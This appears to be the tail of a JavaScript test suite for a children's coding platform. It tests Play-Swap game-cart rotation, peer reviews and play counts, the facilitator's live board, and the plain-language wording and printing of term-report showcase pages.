  assert got['cart'] and got['cart']['title'].split(' ')[0] != name
  if name == 'Mpho':
    assert got['easy'], 'Mpho gets an easy cart'
  for k in range(5):
    got, err = store.playswap_for_token(tokens[name], swap_now=True)
    assert got['ownerId'] != kids[name], ('swap landed on own', name)
mine, err = store.cart_report(tokens['Thabo'], kids['Thabo'], {'kind': 'kind', 'chip': 'fun'})
assert err, 'own review refused'
played, err = store.cart_play(tokens['Mpho'], kids['Naledi'])
assert not err and played['plays'] == 1
played, err = store.cart_play(tokens['Mpho'], kids['Naledi'])
assert played['plays'] == 1, 'one play per child per cart'
row, err = store.cart_report(tokens['Mpho'], kids['Naledi'], {'kind': 'bug', 'did': 'went left', 'expected': 'a wall', 'got': 'walked through'})
assert not err and row['kind'] == 'bug'
bad, err = store.cart_report(tokens['Mpho'], kids['Naledi'], {'kind': 'kind', 'chip': 'rude'})
assert err, 'only kind-word chips'
view = store.arcade(klass['id'])
nal = [c for c in view['carts'] if c['ownerId'] == kids['Naledi']][0]
assert nal['plays'] == 1 and nal['minis'] == 1 and len(nal['reports']) == 1
store.set_arcade(klass['id'], {'hide': kids['Zanele']})
state, err = store.playswap(klass['id'], 'next')
assert state['round'] == 1 and state['carts'] == 3, 'a hidden cart leaves the rotation'
assert all(v != k for k, v in state['pairs'].items())
rep = store.term_report(klass['id'], {'games': [], 'lessons': []})
frozen = {r['firstName']: r['showcaseFrozen'] for r in rep['students']}
assert frozen['Sipho']['cart']['hasCode'] is True and 'code' not in frozen['Sipho']['cart'], 'never the code'
assert 'snapshot' not in frozen['Zanele']['cart'], 'a hidden snapshot stays off the report'
assert frozen['Naledi']['plays'] == 1 and frozen['Naledi']['minis'] == 1
assert store.today_for_token(tokens['Thabo'])['playswap']['on'] is True
state, err = store.playswap(klass['id'], 'stop')
assert state['on'] is False
summary = cs.reward_summary({'thinkaCart_t1': cart('X', '')})
assert 'shipped' in summary['badges']
print(json.dumps(out))
`;
  const run = spawnSync('python3', ['-c', script], {encoding: 'utf8'});
  assert.strictEqual(run.status, 0, run.stderr || run.stdout);
  assert.strictEqual(JSON.parse(run.stdout.trim().split('\n').pop()).checked, 12 * 9 * 2);
});

test('the facilitator runs Play-Swap from the live board (no terminal): Start, Next round, Stop, Hide, Helpful', () => {
  const html = read('appengine/live.html');
  const js = read('appengine/live.js');
  ['liveArcade', 'liveSwapStart', 'liveSwapNext', 'liveSwapStop', 'liveCarts', 'livePairs'].forEach((id) => assert.match(html, new RegExp('id="' + id + '"')));
  assert.match(js, /\/playswap', \{action: action\}/);
  assert.match(js, /\/arcade', \{helpful: rep\.id\}/);
  assert.match(read('build/class_api.py'), /_PLAYSWAP = re\.compile/);
  assert.match(read('appengine/common/class_sync.js'), /location\.href = 'playswap\.html'/, 'laptops open Play-Swap by themselves');
  const page = read('appengine/playswap.html');
  assert.match(page, /cart_sandbox\.js/);
  assert.match(page, /JS-Interpreter\/compressed\.js/);
  assert.doesNotMatch(read('appengine/playswap.js'), /\beval\(|new Function\(/);
});

// ---------------------------------------------------------------------------
// Report showcase copy.

function banned(text) {
  const hits = [];
  if (/\b[A-Z]{2,}\b/.test(text)) hits.push('acronym');
  if (/\b(e\.g\.|etc\.|i\.e\.|Gr |Mr|Mrs|no\.)\b/.test(text) || text.indexOf('&') !== -1) hits.push('abbreviation');
  if (/after-school/i.test(text)) hits.push('after-school');
  if (/\b(he|she|his|her|hers|him|they|them|their)\b/i.test(text)) hits.push('pronoun');
  return hits;
}

function sentences(page) {
  return [].concat(page.built, page.learned, [page.played, page.home, page.heading]).filter(Boolean);
}

test('showcase page copy: plain words, the first name, no acronyms or pronouns, ≤ 30 words a sentence, ≤ 120 words a page', () => {
  const copy = R.ThinkaReportCopy;
  const A = R.ThinkaShowcaseArt;
  const themes = ['karoo-dusk', 'fynbos-neon', 'tidepool-coral', 'rooftop-rain', 'space-veld', 'custom'];
  let pages = 0;
  for (const grade of [4, 5, 6, 7, 8, 9]) {
    themes.forEach((theme, ti) => {
      for (const plays of [0, 1, 14]) {
        const cart = {title: ['Dune Dash', 'Comet Run', 'Bee Line'][ti % 3], theme: theme, launchedAt: plays >= 0 ? 1772450000 : 0, hasCode: grade >= 7,
          sprites: {hero: {from: ti % 2 ? 'own' : 'preset:runner'}, enemy: {from: 'own'}}, level: {from: 'own:paint', own: true},
          rules: {win: ['collect-all', 'survive', 'reach-goal'][ti % 3], enemy: ['patrol', 'chase', 'bounce'][ti % 3], twist: {kind: ['speed-ramp', 'wave-pattern', 'collectible-combo'][ti % 3]}},
          bugs: [{week: 8, fixed: true}]};
        const page = copy.gameShowcase('Thandi', grade, cart, {plays: plays, minis: plays > 1 ? 2 : 0});
        sentences(page).forEach((line) => {
          assert.deepStrictEqual(banned(line), [], line);
          assert.ok(line.split(/\s+/).length <= 30, line);
        });
        assert.ok(copy.showcaseWords(page) <= 120, 'words ' + copy.showcaseWords(page));
        assert.ok(page.built.every((l) => l.indexOf('Thandi') === 0), 'every line starts with the first name');
        assert.match(page.heading, /^Thandi's term project$/);
        if (grade >= 8) assert.ok(page.learned.some((l) => /Computer Applications Technology foundations/.test(l)), 'written out in full, never an acronym');
        pages++;
      }
    });
  }
  // Grades 1–3: scene, story and Turtle.
  [{kind: 'scene', world: 'karoo', data: {stamps: [['bot', 10, 10, 1, 0], ['arrow-up', 20, 20, 1, 1], ['sun', 30, 30, 1, 2]]}, title: 'My Karoo day'},
    {kind: 'story', world: 'fynbos', data: {panels: [{stamps: [['bee', 1, 1, 1, 0]], caption: 'Buzz'}]}, title: 'Bees'},
    {kind: 'turtle', world: 'karoo', data: {strokes: [{d: 'M0 0L5 5', c: 0}], shapes: [{shape: 'star'}, {shape: 'flower'}]}, title: 'Night sky'}].forEach((p) => {
    for (const grade of [1, 2, 3]) {
      const page = copy.pieceShowcase('Lerato', grade, p, A.facts(p));
      sentences(page).forEach((line) => {
        assert.deepStrictEqual(banned(line), [], line);
        assert.ok(line.split(/\s+/).length <= 30, line);
      });
      assert.ok(copy.showcaseWords(page) <= 120);
      pages++;
    }
  });
  const tower = copy.towerShowcase('Ayanda', 5);
  sentences(tower).forEach((line) => assert.deepStrictEqual(banned(line), [], line));
  assert.match(copy.header, /Extra-curricular/);
  assert.doesNotMatch(copy.header, /after-school/i);
  assert.match(copy.projectSentence('Thandi', {title: 'Dune Dash', launchedAt: 5}), /^Thandi built and launched a game called Dune Dash, version 1\.0/);
  const cat = copy.catSentence('Sipho', {systems: 2, sheets: 1, database: 3, info: 2, safety: 2});
  assert.deepStrictEqual(banned(cat), []);
  assert.match(cat, /Computer Applications Technology foundations: .*staying safe online\./);
  // A child's own title is shown as typed, minus anything that could break the page.
  assert.strictEqual(copy.cleanTitle('<b>Dune</b> & Dash!'), 'bDuneb Dash!');
  assert.ok(pages >= 100);
});

test('the report prints a second A4 showcase page per child, straight from the existing report UI', () => {
  const html = read('appengine/report.html');
  const js = read('appengine/report.js');
  const css = read('appengine/report.css');
  assert.match(html, /showcase_art\.js/);
  assert.match(html, /id="reportPrintShowcase"/);
  assert.match(js, /showcasePageFor\(student/);
  assert.match(js, /term-report\?term=1/, 'printing freezes the showcase for the term');
  assert.match(js, /image|sc-snap/);
  assert.match(css, /\.sc-snap \{[^}]*image-rendering: pixelated/);
  assert.match(css, /break-after: page/);
  assert.doesNotMatch(html + js + css, /after-school/i);
});

console.log('\n' + passed + ' tests passed');
